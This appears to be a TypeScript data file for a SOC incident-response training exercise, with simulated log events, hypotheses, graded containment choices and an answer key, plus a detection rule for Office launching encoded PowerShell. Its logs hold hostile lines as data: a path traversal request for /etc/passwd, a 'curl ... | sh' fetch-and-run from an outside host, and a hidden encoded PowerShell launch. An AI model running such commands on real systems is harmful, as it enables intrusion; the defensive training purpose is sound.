export type Severity = 'LOW' | 'MEDIUM' | 'HIGH' | 'CRITICAL'
export interface SocEvent { id: string; time: string; host: string; severity: Severity; source: string; message: string; detail: string; story: boolean; verdict: 'true-positive' | 'false-positive' | 'benign' }

export const socEvents: SocEvent[] = [
  { id: 'e7', time: '00:58:21', host: 'web-01', severity: 'LOW', source: 'auth', message: 'VPN login: student', detail: 'user=student src=10.8.0.14 method=vpn mfa=passed', story: false, verdict: 'benign' },
  { id: 'e8', time: '01:05:44', host: 'ws-14', severity: 'LOW', source: 'av', message: 'Signature update completed', detail: 'engine=4.18 sigs=1.403.221 status=ok', story: false, verdict: 'benign' },
  { id: 'e1', time: '01:12:03', host: 'fw-edge', severity: 'MEDIUM', source: 'firewall', message: 'Four-port SYN scan from 203.0.113.45', detail: 'src=203.0.113.45 dst=10.10.24.18 ports=22,80,443,8080 flags=S count=412', story: true, verdict: 'true-positive' },
  { id: 'e9', time: '01:30:10', host: 'db-01', severity: 'LOW', source: 'cron', message: 'Nightly backup started by backup_svc', detail: 'user=backup_svc job=/opt/backup.sh schedule=01:30 daily', story: false, verdict: 'benign' },
  { id: 'e2', time: '01:41:12', host: 'web-01', severity: 'MEDIUM', source: 'waf', message: 'Path traversal pattern in /download', detail: 'GET /download?file=../../../../etc/passwd src=203.0.113.45 status=200', story: true, verdict: 'true-positive' },
  { id: 'e3', time: '01:41:16', host: 'web-01', severity: 'HIGH', source: 'edr', message: 'httpd spawned /bin/sh', detail: 'parent=httpd(1187) child=/bin/sh -c "curl 203.0.113.45/s|sh" user=www-data', story: true, verdict: 'true-positive' },
  { id: 'e4', time: '01:57:40', host: 'web-01', severity: 'HIGH', source: 'auth', message: 'SSH login as backup_svc to db-01', detail: 'user=backup_svc src=web-01 dst=db-01 method=password (service accounts should use keys)', story: true, verdict: 'true-positive' },
  { id: 'e5', time: '02:03:55', host: 'ws-14', severity: 'HIGH', source: 'edr', message: 'winword.exe spawned powershell.exe -enc', detail: 'parent=winword.exe(3880) child=powershell.exe(4120) args="-nop -w hidden -enc JABjAD0ATgBlAHcALQBPAGIA…"', story: true, verdict: 'true-positive' },
  { id: 'e6', time: '02:14:09', host: 'db-01', severity: 'CRITICAL', source: 'netflow', message: '4.2 GB outbound transfer to 198.51.100.23', detail: 'src=db-01:51544 dst=198.51.100.23:443 bytes=4.2G duration=11m baseline=12MB/day', story: true, verdict: 'true-positive' },
  { id: 'e10', time: '02:20:31', host: 'fw-edge', severity: 'MEDIUM', source: 'firewall', message: 'Blocked outbound DNS to 192.0.2.53', detail: 'src=ws-22 dst=192.0.2.53:53 action=deny policy=internal-dns-only', story: false, verdict: 'benign' },
]

export const hypotheses = [
  { id: 'bad-1', text: 'We might have been hacked somewhere.' },
  { id: 'good', text: 'An attacker is launching encoded PowerShell from Office documents on workstations.' },
  { id: 'bad-2', text: 'A nation-state group is definitely inside the network.' },
]

export const containment = [
  { id: 'shutdown-db-01', label: 'Power off db-01', feedback: 'This destroys volatile evidence and takes the business database offline.' },
  { id: 'isolate-db-01', label: 'Network-isolate db-01', feedback: 'Exfiltration stopped. db-01 stays powered on for forensics.' },
  { id: 'disable-backup_svc', label: 'Disable backup_svc account', feedback: 'The attacker’s lateral-movement credential is revoked.' },
  { id: 'block-ip', label: 'Block 198.51.100.23 at the edge', feedback: 'Good supporting control. Attackers can switch IPs, so pair it with isolation.' },
  { id: 'reimage-all', label: 'Reimage every server now', feedback: 'Too broad: wipes evidence and causes a full outage before scoping is done.' },
]
export const goodContainment = new Set(['isolate-db-01', 'disable-backup_svc', 'block-ip'])

export const detectionRule = 'title: Office spawning encoded PowerShell\nlogsource: { product: windows, category: process_creation }\ndetection:\n  parent: { Image|endswith: [\\winword.exe, \\excel.exe] }\n  child:  { Image|endswith: \\powershell.exe, CommandLine|contains: " -enc" }\n  condition: parent and child\nlevel: high'
